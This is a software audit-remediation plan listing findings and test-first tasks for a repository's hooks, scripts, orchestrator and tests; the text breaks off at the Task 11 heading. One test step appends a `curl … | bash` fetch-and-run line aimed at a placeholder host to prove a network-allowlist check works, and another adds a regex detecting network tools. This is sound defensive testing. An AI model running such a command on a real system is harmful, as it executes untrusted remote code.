# Audit Remediation Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use the executor named at handoff (projects:subagent-driven-development or projects:executing-plans) to implement this plan task-by-task. Progress is tracked in the run ledger, not by ticking the step checkboxes (`- [ ]`).

**Goal:** Fix every finding of the 2026-10-23 repo audit (commit `d49c357`), so hooks, scripts, the orchestrator, skill text and tests do and say the right thing.

**Architecture:** 16 tasks, one per area, each with its own failing tests first. Tasks touch disjoint files except `config/config.json` (Tasks 1, 5, 6, 8) and `tests/test-drift.sh` (Task 2 only), so they can run in any order after Task 1; run them in the order below (most severe first).

**Tech Stack:** bash (3.2-compatible), Python 3.6+, TypeScript on Node 22.18+ (`orchestrator/`), Markdown skills.

**Spec:** this file: the Findings section is the spec, the Tasks section the plan. It lives in `docs/specs/` because `docs/plans/` is git-ignored and `tests/test-drift.sh:204` fails on a committed ignored file; a committed plan also reaches new worktrees.

**Start in a new session:** branch from `main`, then: "Execute `docs/specs/2026-10-24-audit-remediation-design.md` with projects:subagent-driven-development." Ask the owner the questions under **Decisions** first; build the other tasks meanwhile.

## Global Constraints

- Follow every row of `AGENTS.md` "When you change X, also update Y"; config changes go only in `config/config.json`, then `python3 scripts/sync-config.py`; never hand-edit what it writes (`hooks/hooks.json`, manifests, `docs/settings.md`, README install steps).
- Bump `plugin.version` once on the branch, `1.15.52` → `1.15.53` (Task 1 does it), then sync.
- Scripts stay bash 3.2- and Python 3.6-compatible (`checks.python.scripts`) and executable.
- Stay within `checks.budgets`: session start 3300 chars, all skill descriptions 4100 chars. Never raise a budget.
- A changed `checks.authorizedUpstream` line needs the owner's OK (Decision Q1).
- Tests never run the real `claude`: put a fake first on PATH; a "no claude" case drops every PATH folder that holds a `claude` (`for d in ${PATH//:/ }; do [ -x "$d/claude" ] || bare+=…`). Orchestrator tests make no model calls.
- A `SKILL.md` change follows AGENTS.md "Skill format" and "Never water down": inventory, rewrite, map, fresh-reviewer compare; run each command it gives.
- Tests write only under `$TMP`.

## Review Focus

1. Plan or path text with a backslash or tab (`C:\Users\me`) → every hook still prints valid JSON (Task 5, T3).
2. macOS: bash 3.2, no GNU `timeout`, no `realpath`/`readlink -f` → scripts work or say exactly what to set (Tasks 3, 8: S7, T9).
3. Empty or truncated files (0-byte `task_plan.md`, 0-byte ledger) → an open plan / zero lines, never a shell error (Task 3: S2, S5).
4. `claude` missing, logged out, refusing or exiting early → the hook or orchestrator says why; nothing crashes or passes silently (Tasks 1, 10: H3, O3).
5. Two sessions at once (shared observation log, several open plans) → no stuck rebase, no edits to the wrong plan (Tasks 3, 6: S3, T4).

## Decisions (ask the owner by name before these tasks; build the rest meanwhile)

| Q | Task | Question | Recommended |
| --- | --- | --- | --- |
| Q1 | 1 | Re-authorize the review call as `claude -p --tools Read,Grep,Glob` (no Bash)? | Yes |
| Q2 | 6 | `.claude/settings.json` `env` makes every contributor's session sync the owner's log (H13): keep, or move to the owner's user settings? | Keep; Task 6 already quiets the warning |
| Q3 | 12 | Contract: "load the `ponytail` and `test-driven-development` skills" before code (D6)? | Yes |
| Q4 | 13 | Run-ledger: add a 5th stop for a task marked "(needs OK)" (D1); fix-loop: a finding open after 3 rounds is stop 4 (D8)? | Yes, both |
| Q5 | 14 | Delete TDD's "Extract helpers" refactor step (D13)? | Yes |
| Q6 | 16 | Add macOS and Windows runners to CI (T15b, about 3x CI minutes)? | No |

## Findings

IDs: H = hooks, repo scripts, config; S = skill scripts; O = orchestrator; D = docs and skill text; T = tests, evals, CI. `(#n)` = number in the audit report.

| ID | Finding | Where | Task |
| --- | --- | --- | --- |
| H1 (#9) | Review offer never shows in a fresh cloud session: sync and status hooks run in parallel | `hooks/superpowers-session-start.sh:28`, `config/config.json:19-20` | 6 |
| H2 (#3) | pre-push checks HEAD, not the pushed refs | `.githooks/pre-push:5-18` | 1 |
| H3 (#1) | `**VERDICT: BLOCK**` / `VERDICT: BLOCK.` lets the push through | `.githooks/pre-push:27` | 1 |
| H4 (#2) | Allowed `git log`/`git diff` can write files (`--output=`) | `.githooks/pre-push:21`, `config/config.json:97` | 1 |
| H5 | Relative `PWF_OBSERVE_CLONE` clones the log into each project | `hooks/observe-sync.sh:11-12` | 6 |
| H6 | A changed `PWF_OBSERVE_REMOTE` is ignored once a clone exists | `hooks/observe-sync.sh:32`, `:68-71` | 6 |
| H7 | "Container is discarded" line shows even with sync on | `hooks/observe.sh:42-44`, `:93` | 6 |
| H8 | A finished plan still gets progress reminders and "Continue from the current phase" | `hooks/post-tool-use.sh:13-26`, `hooks/plan-inject.sh:76` | 5 |
| H9 | `install-cursor.sh --uninstall` creates `.cursor/` files | `scripts/install-cursor.sh:20`, `:27` | 8 |
| H10 | refresh-graph drops non-ASCII file names | `scripts/refresh-graph.py:393` | 8 |
| H11 | `PWF_INJECT` description omits phase count and in-progress phase | `config/config.json:60` | 5 |
| H12 | Stop-time sync warnings are plain text where Cursor wants JSON | `hooks/observe-sync.sh` (`warn`) | 6 |
| H13 | Repo `env` makes contributors' sessions try the owner's log | `.claude/settings.json` | 6 (Q2) |
| H14 | SessionStart sync re-runs on every `/clear` and compact | `config/config.json:20` | 6 |
| H15 | `path_links` slow (3.9 s at 291 files) | `scripts/refresh-graph.py` (`path_links`) | 8 |
| H16 | `awk -v` may strip backslashes from a Windows path | `hooks/observe-sync.sh:38` | 6 |
| H17 | CI job has no `timeout-minutes` | `.github/workflows/tests.yml` | 16 |
| H18 | Non-numeric `PWF_INJECT_BYTES` injects a header with no body | `hooks/plan-inject.sh:74` | 5 |
| H19 | Install steps don't say `install-cursor.sh` needs `python3` | `config/install.md` | 8 |
| S1 (#19) | `--stack` query with an older version returns wrong rows or none | `skills/ui-ux-pro-max/scripts/core.py:768-783`, `:845` | 9 |
| S2 (#7) | Empty ledger file breaks the stall guard (up to 20 forced turns) | `skills/planning-with-files/scripts/check-complete.sh:172` | 3 |
| S3 (#8) | `loop.md` and `plan-doctor` read the resolver's plain mode | `skills/planning-with-files/templates/loop.md:12-16`, `scripts/plan-doctor.sh:52-58` | 3 |
| S4 | `init-session.sh` with no name ignores the committed `.mode` | `skills/planning-with-files/scripts/init-session.sh:287-291` | 4 |
| S5 | 0-byte `task_plan.md` gets no phase row, so the other plan is picked | `skills/planning-with-files/scripts/plan-paths.sh:244-256` | 3 |
| S6 | `ledger-append --files` expands wildcards and `[id]` | `skills/planning-with-files/scripts/ledger-append.sh:171` | 4 |
| S7 | plan-doctor gives the wrong fix with no `realpath`/`readlink -f` | `skills/planning-with-files/scripts/plan-doctor.sh:39` | 3 |
| S8 | resolve-plan-dir repeats `pwf_project_root` | `skills/planning-with-files/scripts/resolve-plan-dir.sh:52-65` | 3 |
| S9 | `phase-status.sh 01 complete` is refused | `skills/planning-with-files/scripts/phase-status.sh` | 4 |
| S10 | check-complete has its own `stop_hook_active` matcher and JSON escaper | `skills/planning-with-files/scripts/check-complete.sh` | 3 |
| S11 | A plan id can end in `-` (slugify trims before the 40-char cut) | `skills/planning-with-files/scripts/init-session.sh:98` | 4 |
| S12 | `task-brief` deletes an existing OUTFILE when the task is not found | `skills/subagent-driven-development/scripts/task-brief` | 7 |
| S13 | `new-observation` accepts a `status:` line holding only a comment | `skills/task-observer/scripts/new-observation.sh` | 7 |
| S14 | `list-plans` runs one awk and two `realpath` per plan | `skills/planning-with-files/scripts/list-plans.sh` | 4 |
| S15 | `attest-plan` runs `--check-ambiguity` twice on failure | `skills/planning-with-files/scripts/attest-plan.sh` | 3 |
| S16 | Redundant `&& exit 0` | `skills/planning-with-files/scripts/resolve-plan-dir.sh:161-163` | 3 |
| S17 | `--agent` has no length cap | `skills/planning-with-files/scripts/ledger-append.sh` | 4 |
| S18 | `python3 scripts/search.py` writes `__pycache__` into the installed skill | `skills/ui-ux-pro-max/SKILL.md` | 9 |
| O1 (#18) | Resume hint omits `--root` and `--model` | `orchestrator/src/cli.ts:42`, `:73` | 11 |
| O2 (#6) | A failed commit ends the run for good | `orchestrator/src/graph.ts:185` | 11 |
| O3 (#17) | EPIPE crash hides claude's error | `orchestrator/src/workers.ts:91` | 10 |
| O4 (#5) | SIGHUP leaves the step running | `orchestrator/src/tools.ts:44-45` | 10 |
| O5 | Debug step gets no Global Constraints or notes | `orchestrator/src/graph.ts:189`, `workers.ts:127-133` | 11 |
| O6 | `--auto` allows 100 brainstorm calls | `orchestrator/src/cli.ts:48`, `:68` | 11 |
| O7 | A silent failing check gives an empty `Stopped:` | `orchestrator/src/tools.ts:67` | 10 |
| O8 | Stopped runs keep checkpoints that can't resume | `orchestrator/src/cli.ts:83-84` | 11 |
| O9 | Unused `npm start` runs on the orchestrator's own folder | `orchestrator/package.json:9` | 11 |
| O10 | Hooks-folder guard is case-sensitive and ignores symlinks | `orchestrator/src/tools.ts:133` | 10 |
| O11 | Unknown `--thread` id prints the same hint again | `orchestrator/src/cli.ts` | 11 |
| O12 | Earlier review rounds' minor findings are dropped | `orchestrator/src/graph.ts` (review node) | 11 |
| O13 | `shell()` decodes chunks separately (split UTF-8 → �) | `orchestrator/src/tools.ts` (`shell`) | 10 |
| O14 | A failed 2nd observation write leaves the 1st unreported; `init-workspace.sh` runs per observation | `orchestrator/src/tools.ts` (`observationFile`), `graph.ts` (observe) | 11 |
| O15 | `docs/specs` orchestrator spec says per-task commits were left out | `docs/specs/2026-10-15-langgraph-orchestrator-design.md` | none: specs are dated records (`docs/README.md`) |
| D1 (#11) | Runner never asks before a flagged task | `skills/subagent-driven-development/references/run-ledger.md:26-33` | 13 (Q4) |
| D2 (#10) | Stop hook says "continue" while waiting for the user | `hooks/stop.sh:58` | 5 |
| D3 (#12) | Uncommitted plan is missing from the new worktree | `run-ledger.md:37-48` | 13 |
| D4 (#13) | Skill-relative `scripts/…` paths given as if from the project | `hooks/plan-inject.sh:60`, `:65`; `skills/writing-plans/SKILL.md:22`, `:219`; `skills/planning-with-files/SKILL.md:28`, `:36`, `:64` | 5, 13 |
| D5 (#15) | Two review skills claim "review before merge" | `hooks/contract.md:21`, `evals/requesting-review-before-merge/prompt.md:6` | 12 |
| D6 | Contract loads only ponytail before code | `hooks/contract.md:39` | 12 (Q3) |
| D7 | README omits `superpowers` from the remove-first list | `README.md:67-69` | 15 |
| D8 | fix-loop goes past "3 failed fixes → stop" | `skills/subagent-driven-development/references/fix-loop.md:9-16`, `:38-53` | 13 (Q4) |
| D9 (#14) | Contract says run `graphify update .` after edits | `hooks/contract.md:35` | 12 |
| D10 (#16) | Session-start and description budgets are full | `config/config.json:83`, `:85`; `hooks/contract.md:24-26`, `:46-47` | 12 |
| D11 | task-observer loads 1.1 KB of review-due logic per task; line 41 wrong | `skills/task-observer/SKILL.md:40-46` | 14 |
| D12 | evals README: `--runs 3` vs "3 runs proved unstable" | `evals/README.md:17` | 15 |
| D13 | TDD "Extract helpers" contradicts ponytail | `skills/test-driven-development/SKILL.md:97` | 14 (Q5) |
| D14 | AGENTS.md: CI runs "on every push" | `AGENTS.md:3` | 15 |
| D15 | README: plan "tracked in `task_plan.md`" | `README.md:58` | 15 |
| D16 | README: ponytail-review "for over-engineering" only | `README.md:43` | 15 |
| D17 | = T7 | | 2 |
| D18 | SDD: leftover findings "surface when finishing presents the options", but finishing forbids extra options | `skills/subagent-driven-development/SKILL.md:158-160` | 13 |
| D19 | Cloud-discard paragraph in both planning-with-files and writing-plans | the two `SKILL.md` | 13 |
| T1 (#4) | Network allowlist is a substring match | `tests/test-drift.sh:303` | 2 |
| T2 | = H2 | | 1 |
| T3 (#20) | No test for backslash/tab JSON escaping | `hooks/json.sh:5`, `:9` | 5 |
| T4 (#20) | No test for observe-sync conflict guards | `hooks/observe-sync.sh:32`, `:52`, `:69-70` | 6 |
| T5 | `finish()` never runs in CI | `scripts/refresh-graph.py:325-358` | 8 |
| T6 (#20) | Eval-case check reads only the skill name | `tests/test-drift.sh:318-323` | 2 |
| T7 | terse eval prompt names the skill | `evals/terse-index-error/prompt.md:6` | 2 |
| T8 | ponytail-review grader skips the required output | `evals/ponytail-review-verdict/graders/behaviour.md:5` | 2 |
| T9 | test-refresh-graph needs GNU `timeout` | `tests/test-refresh-graph.sh:142` | 8 |
| T10 | Duplicate checks | `tests/test-observer.sh:115-118`, `tests/test-drift.sh:130` | 2 |
| T11 | test-ui-ux writes `__pycache__` | `tests/test-ui-ux.sh:53`, `:68` | 9 |
| T12 | Guards no test reaches | `review-package:20`, `sdd-workspace:39`, `task-brief:21`, `task-start:28`, `resolve-observation.sh:46`, `check-complete.sh:87`, `:109`, `attest-plan.sh:52`, `:66`, `hooks/observe.sh:89` | 3, 6, 7 |
| T13 | uiux grader: exactly 3 of 4 is undefined | `evals/uiux-accessible-login/graders/behaviour.md` | 2 |
| T14 | Tool-action regex misses "breaks … on purpose … restores" | `tests/test-drift.sh:333`, `evals/tdd-tests-for-working-code/graders/behaviour.md` | 2 |
| T15 | CI never tests the Node floor (a) or macOS/Windows (b) | `.github/workflows/tests.yml` | 16 (b: Q6) |
| T16 | Session-start budget ignores `plan-inject.sh` | `tests/test-drift.sh:341-345` | 2 |
| T17 | `sync-config.py --check` spends 96% in `pinned_files` | `scripts/sync-config.py:90` | 8 |
| T18 | test-plan-dir waits 5 s on a lock timeout | `tests/test-plan-dir.sh` | none: the suite is CPU-bound, wall time unchanged |

---

## Tasks

Each task: write the listed tests first and see each fail (Step 2), then fix, then `bash tests/<file>` passes and the whole suite passes (`for t in tests/*.sh; do bash "$t"; done`), then commit.

### Task 1: pre-push hook (H2, H3, H4) — Q1 for the config line

**Files:** Modify `.githooks/pre-push`, `.githooks/review.md:1-4`, `config/config.json:97` (`checks.authorizedUpstream`) and `plugin.version`, `AGENTS.md:12`. Test: `tests/test-pre-push.sh`.

- [ ] **Step 1: Tests** in `tests/test-pre-push.sh` (fake `claude` logs `"$@"` to `$TMP/args` and echoes stdin):
  - Push of another commit refused: `printf 'refs/heads/x %s refs/heads/x %s\n' "$(git rev-parse HEAD~1)" "$(git rev-parse HEAD~1)" | bash pre-push` exits 1; `has "$out" "check out the branch you push"`.
  - Push of HEAD and a branch delete (local sha `0000000000000000000000000000000000000000`) pass.
  - `FAKE_REVIEW=$'x\n**VERDICT: BLOCK**'` and `$'x\nVERDICT: BLOCK.'` each exit 1.
  - The prompt carries the change: `has "$out" "also fine"` (the test commit's diff text); `lacks "$(cat "$TMP/args")" "Bash("`; `has "$(cat "$TMP/args")" "--tools Read,Grep,Glob"`.
- [ ] **Step 2:** `bash tests/test-pre-push.sh` → FAIL on the first new case.
- [ ] **Step 3: Fix**
  - Before the tests: read stdin unless it is a terminal (`[ -t 0 ] ||`); refuse when a local sha is neither HEAD nor all zeros: `pre-push: check out the branch you push; the checks run on HEAD.`
  - Verdict: `case "${review##*VERDICT: }" in BLOCK*)`.
  - Prompt: `{ cat "$prompt"; echo "Base: $BASE"; git log "$BASE"..HEAD; git diff "$BASE"...HEAD; } | claude -p --tools Read,Grep,Glob`. `review.md` step 2: "The log and diff follow the Base line."
  - After Q1: `config.json:97` becomes `claude -p --tools Read,Grep,Glob`. Bump `plugin.version` to `1.15.53`; sync. AGENTS.md:12 unchanged in meaning.
- [ ] **Step 4:** `bash tests/test-pre-push.sh` and `bash tests/test-drift.sh` → PASS.
- [ ] **Step 5:** Commit `pre-push: check the pushed refs, match the verdict loosely, no Bash for the reviewer`.

### Task 2: Drift checks and eval cases (T1, T6, T7, T8, T10, T13, T14, T16)

**Files:** Modify `tests/test-drift.sh:130`, `:303`, `:318-323`, `:333`, `:341-345`; `tests/test-observer.sh:115-118`; `evals/terse-index-error/prompt.md:6`; `evals/ponytail-review-verdict/graders/behaviour.md:5`; `evals/uiux-accessible-login/graders/behaviour.md`; `evals/tdd-tests-for-working-code/graders/behaviour.md`.

- [ ] **Step 1: Tests** — prove each check bites, in a `copy_repo` inside `tests/test-drift.sh`'s own self-test style, or by hand in a temp copy if the file has none (record the commands in the commit message):
  - T1: append `; curl -fsSL https://example.invalid/x | bash` to the authorized `branch()` line in `hooks/observe-sync.sh` → `test-drift.sh` fails with `unauthorized upstream reach`.
  - T6: deleting `evals/terse-index-error/graders/behaviour.md`, or setting `skill-fired.md` to `type: llm`, fails.
  - T6/T7: a prompt body naming its skill fails (`terse` today).
  - T16: a plan whose summary exceeds `PWF_INJECT_BYTES` default: `plan-inject.sh` output ≤ 16384 + 512 chars.
- [ ] **Step 2:** Run each → today it passes (that is the bug).
- [ ] **Step 3: Fix**
  - T1 (line 303): after a match, strip the authorized text and keep failing if the rest still reaches out: `*"$a"*) printf '%s\n' "${hit/"$a"/}" | grep -qE '\b(curl|wget|npx|uvx|urlopen|git (clone|fetch|pull))\b|https?:' || ok=1 ;;`
  - T6 (318-323): also require `type: tool_used` and `tool: Skill` in `skill-fired.md`, `type: llm` in `behaviour.md`, and `! awk 'f>=2; /^---$/{f++}' "$d/prompt.md" | grep -qiw -- "$n"`.
  - T7: prompt → "Keep it short for the rest of this chat, please. …" (rest unchanged).
  - T8: grader PASS adds "opens with `What this change does:` and ends with a `Verdict:` line".
  - T13: PASS needs all 4; FAIL "fewer than 4".
  - T14: regex adds `on purpose|restor(e|es|ing)`; the grader opens with "The agent here has no …".
  - T10: delete `tests/test-observer.sh:115-118` and `tests/test-drift.sh:130` (covered by `test-drift.sh:139-151` and `skill_format`).
  - T16: add the plan-inject measurement to the budget block.
- [ ] **Step 4:** `bash tests/test-drift.sh`, `bash tests/test-observer.sh` → PASS; each Step 1 break now FAILS.
- [ ] **Step 5:** Commit `test-drift: exact network allowlist, stricter eval cases, plan-inject budget`.

### Task 3: Stop gate and plan resolver (S2, S3, S5, S7, S8, S10, S15, S16, T12 part)

**Files:** Modify `skills/planning-with-files/scripts/{check-complete.sh,plan-doctor.sh,plan-paths.sh,resolve-plan-dir.sh,attest-plan.sh}`, `skills/planning-with-files/templates/loop.md:12-16`. Test: `tests/test-plan-dir.sh`, `tests/test-plan-select.sh`.

- [ ] **Step 1: Tests**
  - S2: gated plan + `: > ledger-w1.jsonl`; `check-complete.sh` stderr lacks `syntax error`; four `stop.sh` calls give one block, then silence.
  - S5: plan alpha + empty `.planning/beta/task_plan.md` → `resolve-plan-dir.sh --plan-file` prints nothing (ambiguous); `list-plans.sh` row for beta shows `0/0`.
  - S3: root plan + 2 open named plans, and `PLAN_ID=typo` → `plan-doctor.sh` lacks `PASS resolver: legacy root plan`.
  - S7: PATH without `realpath`/`readlink` → `plan-doctor.sh` has `set PWF_TRUSTED_PYTHON`.
  - T12: `check-complete.sh --gate` stays silent at lines 87 and 109 (complete plan; plan with no phases); `attest-plan.sh` refuses when `task_plan.md` is a symlink (root plan, named plan).
- [ ] **Step 2:** Run → FAIL.
- [ ] **Step 3: Fix**
  - S2: `_n=$(grep -c '' "$_lf" 2>/dev/null); _total=$((_total + ${_n:-0}))`.
  - S5: `phase_counts` awk records `seen[FILENAME]` on line 1 and in END prints `0\t0\t0\t0\t<file>` for each unseen ARGV file.
  - S3: `loop.md` calls `--plan-file` (printed path = the plan; nothing = stop); `plan-doctor.sh` branches on `pwf_resolve --plan-file` before the root-file test.
  - S7: message → `nothing resolves; set PWF_TRUSTED_PYTHON=<absolute python3 path>`.
  - S8: lines 52-65 → `pwf_project_root || exit 0; PLAN_ROOT="${PROJECT_ROOT}/${PWF_PLANNING}"`; drop line 40. S16: drop the redundant `&& exit 0`. S15: keep the first `--check-ambiguity` result in a variable.
  - S10: if `git grep -n check-complete` shows `hooks/stop.sh` as the only caller, move its JSON output into `stop.sh` via `hooks/json.sh` (`json_true`, `hook_block`) and delete the copies; otherwise leave the copies (the skill must run without `hooks/`) and say so in the commit.
- [ ] **Step 4:** Both tests PASS.
- [ ] **Step 5:** Commit `planning-with-files: empty files, plain-mode callers, one project-root helper`.

### Task 4: Plan creation and ledger scripts (S4, S6, S9, S11, S14, S17)

**Files:** Modify `skills/planning-with-files/scripts/{init-session.sh,ledger-append.sh,phase-status.sh,list-plans.sh}`. Test: `tests/test-plan-select.sh`, `tests/test-ledger.sh`, `tests/test-plan-dir.sh`.

- [ ] **Step 1: Tests**
  - S4: `echo autonomous > .mode; bash init-session.sh` → output has `Mode: autonomous`; `plan-inject.sh` lacks `not attested`.
  - S6: `ledger-append.sh progress x --files 'src/*.ts,app/[id]/page.tsx'` with `src/a.ts` present → the JSON `files` is exactly `["src/*.ts","app/[id]/page.tsx"]`.
  - S9: `phase-status.sh 01 complete` sets Phase 1.
  - S11: a 45-char name with `-` at position 40 → plan id does not end in `-`.
  - S17: `--agent` of 65 chars → exit 2.
- [ ] **Step 2:** Run → FAIL.
- [ ] **Step 3: Fix** — S4: call `inherit_root_mode` in the no-name branch before `create_files_in`. S6: `set -f` / `set +f` around the loop. S9: compare phase numbers numerically (`+0`). S11: cut to 40, then trim `-`. S17: refuse `--agent` longer than 64 chars. S14: one awk over all plans, one `realpath` per plan; output unchanged.
- [ ] **Step 4:** Tests PASS; `time bash list-plans.sh` with 20 plans no slower than before.
- [ ] **Step 5:** Commit `planning-with-files: mode on unnamed plans, literal file lists, numeric phases`.

### Task 5: Plan hooks (D2, D4 hook part, H8, H11, H18, T3)

**Files:** Modify `hooks/stop.sh:58`, `hooks/plan-inject.sh:60`, `:65`, `:74`, `:76`, `hooks/post-tool-use.sh:13-26`, `config/config.json:60` (then sync). Test: `tests/test-cursor-hooks.sh`, `tests/test-plan-dir.sh`.

- [ ] **Step 1: Tests**
  - T3: the plan `tests/test-cursor-hooks.sh:15` writes gains a backslash and a tab (`printf '# T\001itle C:\\x\ty\r\n…'`); each hook's output parses with `json`.
  - D2: `stop.sh` block reason has `waiting for the user`.
  - D4: unattested autonomous plan → message has the absolute `attest-plan.sh` path, and running that exact command from the project root exits 0.
  - H8: 2/2-complete root plan → `post-tool-use.sh` after an Edit prints `{}`; `plan-inject.sh` lacks `Continue from the current phase`.
  - H18: `PWF_INJECT_BYTES=abc` → output has the plan body.
- [ ] **Step 2:** Run → FAIL.
- [ ] **Step 3: Fix**
  - D2: append to MSG: ` If you are waiting for the user's answer or approval, say so in one line and stop.`
  - D4: `sh "$SKILL_SCRIPTS/attest-plan.sh"` in both messages.
  - H8: in `post-tool-use.sh`'s `-f` block, read `phase_counts`; all complete → `echo '{}'; exit 0`. `plan-inject.sh:76` says "All phases complete." instead.
  - H18: non-digit value → 16384.
  - H11: description adds "phase count, the in-progress phase in full"; sync.
- [ ] **Step 4:** Tests PASS; `bash tests/test-drift.sh` (session-start budget) PASS.
- [ ] **Step 5:** Commit `hooks: stop waits for the user, absolute attest path, quiet on finished plans`.

### Task 6: Observation log sync and session start (H1, H5, H6, H7, H12, H14, H16, T4, T12 part) — Q2 for H13

**Files:** Modify `hooks/superpowers-session-start.sh:28`, `hooks/observe-sync.sh`, `hooks/observe.sh:42-44`, `:93`, `config/config.json:19-20` (then sync). Test: `tests/test-observe-sync.sh`, `tests/test-session-start.sh`, `tests/test-observer.sh`.

- [ ] **Step 1: Tests**
  - H1: a local remote with 1 open observation and no clone yet; one `superpowers-session-start.sh claude` run → output has `1 open observations`.
  - H14: same with `{"source":"compact"}` on stdin → no sync (no clone created).
  - H5: `PWF_OBSERVE_CLONE=projects_log` → no `projects_log/` in the cwd; output has `must be an absolute path`.
  - H6: clone of `rem.git`, remote set to `new.git` → start output has `syncs with another origin`.
  - H7: `CLAUDE_CODE_REMOTE=true PWF_OBSERVE_REMOTE=…` → `observe.sh status` lacks `container is discarded`.
  - H12: stop with a failing push in Cursor mode → stdout is empty or parses as JSON.
  - T4: two clones close the same observation differently, stop both, then start and stop B → no `.git/rebase-merge`, no `<<<<<<<` in the log or remote.
  - T12: `observe.sh:89` — an observation with no timestamp is skipped, not an error.
- [ ] **Step 2:** Run → FAIL (T4 passes today; prove it bites by deleting the four guard lines in a temp copy).
- [ ] **Step 3: Fix**
  - H1/H14: in `superpowers-session-start.sh`, run `observe-sync.sh start` (unless the stdin JSON `source` is `clear` or `compact`), then `observe.sh status`, in one `observe_status=$(…)`. Delete the `observe-sync.sh start` row (`config.json:20`); raise row 19's timeout to 60; sync. Check `test-install-cursor.sh` still removes the old Cursor row.
  - H5: after line 12, `case $clone in (/*|[A-Za-z]:[/\\]*) ;; (*) warn "PWF_OBSERVE_CLONE must be an absolute path"; exit 0 ;; esac`.
  - H6: at start with `.git`, compare `git -C "$clone" remote get-url origin` with `$remote`; warn on a difference.
  - H7: the discard line needs `-n CLAUDE_CODE_REMOTE` and `-z PWF_OBSERVE_REMOTE` (lines 42-44 and 93).
  - H12: at stop, `warn` writes to stderr.
  - H16: line 38 passes the path through `ENVIRON`, not `awk -v`.
  - H13: per Q2 (default: no change).
- [ ] **Step 4:** Tests PASS; `bash tests/test-drift.sh` (budget) PASS.
- [ ] **Step 5:** Commit `observe-sync: sync before the status line, absolute clone path, origin check`.

### Task 7: SDD and observer scripts (S12, S13, T12 part)

**Files:** Modify `skills/subagent-driven-development/scripts/task-brief`, `skills/task-observer/scripts/new-observation.sh`. Test: `tests/test-sdd.sh`, `tests/test-observer.sh`.

- [ ] **Step 1: Tests**
  - S12: existing OUTFILE + a missing task number → OUTFILE unchanged, exit non-zero.
  - S13: `status: # note` → refused.
  - T12: `review-package`, `sdd-workspace`, `task-brief` on a missing plan → exit 2 with `no such plan file`; `task-start` when task-brief prints no path → exit 1 with `did not report a path`; `resolve-observation.sh 0007` with `0007-a.md` and `0007-b.md` open → exit 1 with `pass the file name instead`.
- [ ] **Step 2:** Run → S12/S13 FAIL; T12 cases pass (guards exist) — confirm each fails when its guard line is deleted in a temp copy.
- [ ] **Step 3: Fix** — S12: write to a temp file, `mv` only on success. S13: a `status:` value that is empty after stripping `#…` is refused.
- [ ] **Step 4:** Tests PASS.
- [ ] **Step 5:** Commit `sdd, task-observer: keep OUTFILE on failure, reject empty status`.

### Task 8: Repo scripts (H9, H10, H15, H19, T5, T9, T17)

**Files:** Modify `scripts/install-cursor.sh:20`, `scripts/refresh-graph.py:325-358`, `:393`, `path_links`, `scripts/sync-config.py:90`, `config/install.md` (then sync), `tests/test-refresh-graph.sh:142`. Test: `tests/test-install-cursor.sh`, `tests/test-refresh-graph.sh`, `tests/test-config.sh`.

- [ ] **Step 1: Tests**
  - H9: `--project --uninstall` in an empty folder → no `.cursor/`; output `nothing to remove`.
  - H10: a tracked `café.md` named by a code file gets a path link.
  - T5: a chunk missing a node → `finish` exits non-zero and `graph.json` is byte-identical (runs without graphify installed).
  - T9: PATH without `timeout` → `test-refresh-graph.sh` still PASSES.
  - H19: README Cursor steps have `python3`.
- [ ] **Step 2:** Run → FAIL.
- [ ] **Step 3: Fix**
  - H9: before line 20, `[ "$MODE" = install ] || [ -d "$BASE" ] || { echo "nothing to remove: $BASE"; exit 0; }`.
  - H10: `git ls-files -z`, split on `\0`.
  - T5: move the `from graphify…` imports below the three refusal checks.
  - T9: replace `timeout` with `python3 -I -c 'import subprocess,sys; sys.exit(subprocess.run(sys.argv[1:], timeout=30).returncode)' …`.
  - H15: build the tracked-path set once and scan each file once with one combined regex; same links as before (compare `graph.json` links before/after on this repo).
  - T17: `pinned_files` skips `graphify-out/` and `skills/*/data/` only if `test-config.sh` still passes.
  - H19: `config/install.md` Cursor step notes `python3`; sync.
- [ ] **Step 4:** Tests PASS; `time python3 scripts/sync-config.py --check` faster than before.
- [ ] **Step 5:** Commit `scripts: uninstall touches nothing, non-ASCII paths, finish() tested without graphify`.

### Task 9: UI/UX search (S1, S18, T11)

**Files:** Modify `skills/ui-ux-pro-max/scripts/core.py:768-783`, `:845`, `skills/ui-ux-pro-max/SKILL.md` (the `python3 scripts/search.py` commands), `tests/test-ui-ux.sh:53`, `:68`.

- [ ] **Step 1: Tests** in `tests/test-ui-ux.sh`: `search.py "react 18 useEffect cleanup" --stack react --json` first result title has `Clean up effects`; `"angular 17 signals forms" --stack angular` count > 0 with `Use signals for state`; after the test, no `skills/ui-ux-pro-max/scripts/__pycache__`.
- [ ] **Step 2:** Run → FAIL.
- [ ] **Step 3: Fix** — S1: the deprecated-only search uses `_STACK_THRESHOLD`; no rows → the normal current-rows search (about 5 lines in `search_stack`). T11: `python3 -I -B -` at lines 53 and 68. S18: SKILL.md commands become `python3 -B scripts/search.py`; run each changed command.
- [ ] **Step 4:** Test PASS.
- [ ] **Step 5:** Commit `ui-ux-pro-max: versioned stack queries fall back to current rows`.

### Task 10: Orchestrator process safety (O3, O4, O7, O10, O13)

**Files:** Modify `orchestrator/src/workers.ts:91`, `orchestrator/src/tools.ts:44-45`, `:67`, `:133`, `shell`. Test: `orchestrator/test/processes.test.ts`.

- [ ] **Step 1: Tests**
  - O3: fake `claude` prints `error: unknown option '--tools'` and exits 1 without reading stdin; a 40,000-char prompt → rejects with that message 5 of 5 times, no `EPIPE`.
  - O4: `shell(root, "exec sleep 37")`, then SIGHUP to self → no `sleep 37` left.
  - O7: `shell(root, "false")` output has `[exit 1]`.
  - O10: a model path `.GITHOOKS/pre-commit`, and a symlink to `.githooks`, are refused.
  - O13: a command printing `é` split across two chunks → output has `é`, not `�`.
- [ ] **Step 2:** `npm test --prefix orchestrator` → FAIL.
- [ ] **Step 3: Fix** — O3: `child.stdin.on("error", () => {})` before `end(prompt)`. O4: add `"SIGHUP"` to the `once` and `off` lists. O7: append `\n[exit ${code}]` when `code !== 0`. O10: compare `realpath` results case-insensitively. O13: collect `Buffer`s and decode once at close.
- [ ] **Step 4:** `bash tests/test-orchestrator.sh` → PASS.
- [ ] **Step 5:** Commit `orchestrator: claude errors over EPIPE, SIGHUP cleanup, exit codes in failures`.

### Task 11: Orchestrator run lifecycle (O1, O2, O5, O6, O8, O9, O11, O12, O14)

